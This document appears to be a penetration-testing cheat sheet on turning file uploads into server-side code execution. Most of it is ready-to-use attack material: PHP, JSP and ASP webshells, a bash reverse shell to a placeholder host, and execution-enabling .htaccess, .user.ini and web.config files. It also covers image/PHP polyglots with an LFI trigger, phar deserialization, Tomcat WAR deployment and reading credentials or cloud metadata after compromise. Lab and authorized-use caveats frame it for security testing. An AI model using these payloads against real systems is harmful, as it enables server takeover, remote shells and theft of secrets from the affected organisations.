# Webshell & RCE

Turning a stored file into server-side code execution. Four routes: (1) land an
executable file in a dir that runs it, (2) upload a **config file** that makes an inert
extension execute, (3) smuggle code through a **polyglot/metadata** and trigger it via a
second bug, (4) **phar deserialization**. All shells here are **lab/authorized-use** —
prove exec with `id`/`phpinfo()`/`7*7` first; drop a persistent shell only when the
engagement authorizes it, and clean it up.

Legend: `‹…›` placeholder · `▸` technique · `⚑` quirk · `★` high-signal.

---

## 0. Confirm execution before weaponizing

Upload the smallest proof for the stack, request its URL, and look for the computed
value — not a download, not source:
```php
<?php echo 7*7; ?>          → expect 49
<?php phpinfo(); ?>         → expect the phpinfo page (also leaks config: disable_functions, open_basedir)
```
```jsp
<%= 7*7 %>                   (JSP/Tomcat)
```
```asp
<% Response.Write(7*7) %>    (classic ASP)
```
⚑ Source returned verbatim ⇒ the dir isn't mapped to execute that type → pivot to a
config-file hijack (§2) or a different dir/extension (`02` quirks).

---

## 1. Webshells by stack (lab/authorized-use)

### PHP
```php
<?php system($_GET['c']); ?>                         # /s.php?c=id
<?php echo shell_exec($_REQUEST['c']); ?>
<?php passthru($_GET['c']); ?>
<?=`$_GET[0]`?>                                       # short-tag, dodges "<?php" filter
<script language="php">system($_GET['c']);</script>  # no "<?" at all
```
⚑ If `phpinfo()` shows `disable_functions` blocking `system/exec/...`, fall back to
`proc_open`, `popen`, `` ` `` backticks, `mail()`+`LD_PRELOAD`, FFI, or a PHP-only file
browser (`scandir`+`file_get_contents`) to at least read secrets. Note `open_basedir`.

### JSP (Tomcat / JBoss / WebLogic)
```jsp
<%@ page import="java.util.*,java.io.*" %>
<% Process p=Runtime.getRuntime().exec(request.getParameter("c"));
   BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));
   String l; while((l=r.readLine())!=null){ out.println(l);} %>
```

### ASP / ASPX (IIS)
```asp
<% eval request("c") %>                               # classic ASP
```
```aspx
<%@ Page Language="C#"%><%@ Import Namespace="System.Diagnostics"%>
<% var p=new Process();p.StartInfo.FileName="cmd.exe";
   p.StartInfo.Arguments="/c "+Request["c"];p.StartInfo.RedirectStandardOutput=true;
   p.StartInfo.UseShellExecute=false;p.Start();Response.Write(p.StandardOutput.ReadToEnd());%>
```

### Reverse shell (lab/authorized-use, outbound allowed)
```php
<?php exec("bash -c 'bash -i >& /dev/tcp/‹YOUR-HOST›/‹PORT› 0>&1'"); ?>
```
Listener: `nc -lvnp ‹PORT›`. Prefer a scoped bind/`id` beacon on client work.

---

## 2. Config-file upload → re-enable execution

The highest-value move when an **allowlist** blocks script extensions but lets you drop
other files into the same directory. The uploaded config changes how the server treats
*other* files there. Requires the directory to honor the config (Apache `AllowOverride`,
PHP-FPM `.user.ini`, IIS per-dir `web.config`).

### Apache `.htaccess`
```apache
# map a chosen extension to PHP
AddType application/x-httpd-php .‹rce›
# …then upload shell.‹rce› containing <?php system($_GET['c']); ?>
```
```apache
# force everything in the dir through the PHP engine
<FilesMatch "\.(jpe?g|png|‹rce›)$">
  SetHandler application/x-httpd-php
</FilesMatch>
```
```apache
# treat the .htaccess ITSELF (or an uploaded image) as prepended PHP
php_value auto_prepend_file /var/www/uploads/shell.gif
# a line starting with '#' is a valid htaccess comment AND harmless in the image
```
⚑ `AddHandler application/x-httpd-php .php` already present in a parent config is why
`shell.php.jpg` can run — you may not even need your own `.htaccess`.

### PHP-FPM / CGI `.user.ini`
```ini
auto_prepend_file=shell.gif
# shell.gif holds:  GIF89a;<?php system($_GET['c']); ?>
```
Then hit any `.php` in that directory (even a legitimate one) → your image is prepended
and executes. ⚑ `.user.ini` is re-read on a cache interval (`user_ini.cache_ttl`,
default 300s) — may take a moment.

### IIS `web.config`
```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration><system.webServer><handlers accessPolicy="Read, Script, Write">
  <add name="rce" path="*.‹rce›" verb="*" modules="IsapiModule"
       scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified"/>
</handlers></system.webServer></configuration>
```
Classic-ASP-in-config variant (executes when the dir's config is evaluated):
```xml
<%@ Language="VBScript" %>
<% Response.Write(CreateObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll()) %>
```

### uWSGI `uwsgi.ini`
```ini
[uwsgi]
foo = @(exec://whoami)        # magic var runs the command when the ini is parsed
```

### Build / dependency manifests (CI & dev servers)
```json
// package.json  — runs on `npm install`/build
{ "scripts": { "prepare": "bash -c 'id > /tmp/o'" } }
// composer.json — runs on composer command
{ "scripts": { "pre-command-run": ["php -r 'system(\"id\");'"] } }
```
Python: a `.pth` dropped into `site-packages` runs its `import …` line every interpreter
start; an `__init__.py` runs when the package dir is imported.

---

## 3. Polyglot & metadata smuggling (+ LFI chain)

When content/magic/`getimagesize` checks force a *real* image but you still need code.

**▸ GIF/JPEG + PHP polyglot.** Valid image header + PHP body. Executes if served as (or
mapped to) PHP, or included via LFI.
```
printf 'GIF89a;\n<?php system($_GET["c"]); ?>\n' > shell.php     # or shell.gif + handler
```

**▸ EXIF-embedded PHP + LFI ★.** Store a byte-perfect image anywhere; trigger with a
separate file-include bug (`?page=`, template, avatar renderer) so the upload dir never
needs to execute.
```bash
exiftool -Comment='<?php system($_GET[0]); __halt_compiler(); ?>' real.jpg
mv real.jpg avatar.gif        # upload avatar.gif (passes image checks)
# trigger:
curl 'http://‹target›/index.php?page=/var/www/uploads/avatar.gif&0=id'
```
⚑ `__halt_compiler();` stops PHP before the trailing binary image data causes a parse
error. The include must reach PHP evaluation (LFI, `include($_GET[...])`, phar, `.user.ini`).

**▸ phar:// deserialization ★.** A PHAR's serialized **metadata is unserialized by *any*
filesystem function** given a `phar://` path (`file_exists`, `fopen`, `getimagesize`,
`file_get_contents`, `is_dir`, …) — no explicit `unserialize()` needed. Wrap the PHAR in
a JPEG so the upload passes image validation, then point a filesystem call at it.
```php
// build a phar-in-jpeg (run locally; needs phar.readonly=0):
$p = new Phar('x.phar'); $p->startBuffering();
$p->addFromString('a.txt','x'); $p->setStub('GIF89a<?php __HALT_COMPILER();');
$p->setMetadata(new ‹GadgetClass›(/* props that fire on __destruct/__wakeup */));
$p->stopBuffering();
// prepend image magic so finfo/getimagesize says image:  cat real.jpg x.phar > evil.jpg
```
Trigger: anywhere the app does `file_exists("phar://uploads/evil.jpg/a.txt")` (or any FS
op on a `phar://` path). Build gadget chains with **phpggc** (`phpggc Monolog/RCE1 … --phar`).
See the `deserialization` skill for chains; PortSwigger has a dedicated phar lab.

---

## 4. Getting the file into an executable location

RCE needs the stored file *reachable and executed*. Ways to get there:

- **Writable webroot upload dir** that isn't `php_admin_flag engine off`'d — the default
  win; just request the stored URL.
- **Path traversal** to move the file into the webroot from a non-served upload dir
  (`06`): `filename="../../../../var/www/html/shell.php"`.
- **Zip-slip** a `.php` into the webroot via an archive upload (`06`).
- **Tomcat WAR deploy ★:** package a JSP shell and deploy a context.
  ```bash
  mkdir s && cp shell.jsp s/ && (cd s && jar -cvf ../shell.war .)
  curl -u ‹user›:‹pass› -T shell.war 'http://‹t›:8080/manager/text/deploy?path=/s'
  # → http://‹t›:8080/s/shell.jsp?c=id
  ```
- **PUT method:** if `OPTIONS` shows `PUT`, write directly.
  ```
  PUT /uploads/shell.jsp HTTP/1.1
  Content-Type: application/octet-stream
  <% … jsp shell … %>
  ```
- **LFI/RFI** pointing at the uploaded image (§3).
- **`.user.ini`/`.htaccess`** so an *existing* legit `.php` prepends your code (§2).

---

## 5. From RCE outward (what to actually do)

- Prove it minimally: `id`, `whoami`, `hostname`, `phpinfo()` — screenshot one command.
- Read the obvious secrets in scope: app config/`.env`, DB creds, cloud metadata
  (`http://169.254.169.254/…`), SSH keys — report *access*, don't exfiltrate at scale.
- Note privilege (`www-data` vs root), container vs host, and lateral reach — this drives
  severity. Don't pivot outside the authorized scope.
- Clean up every artifact you dropped; list them in the report.

> Keep the shell scoped (hard-coded single command, your IP only), prefer a one-shot
> `id`/`phpinfo()` PoC over a persistent interactive shell on client work, and remove the
> file when done. A reverse shell is lab/authorized-use.
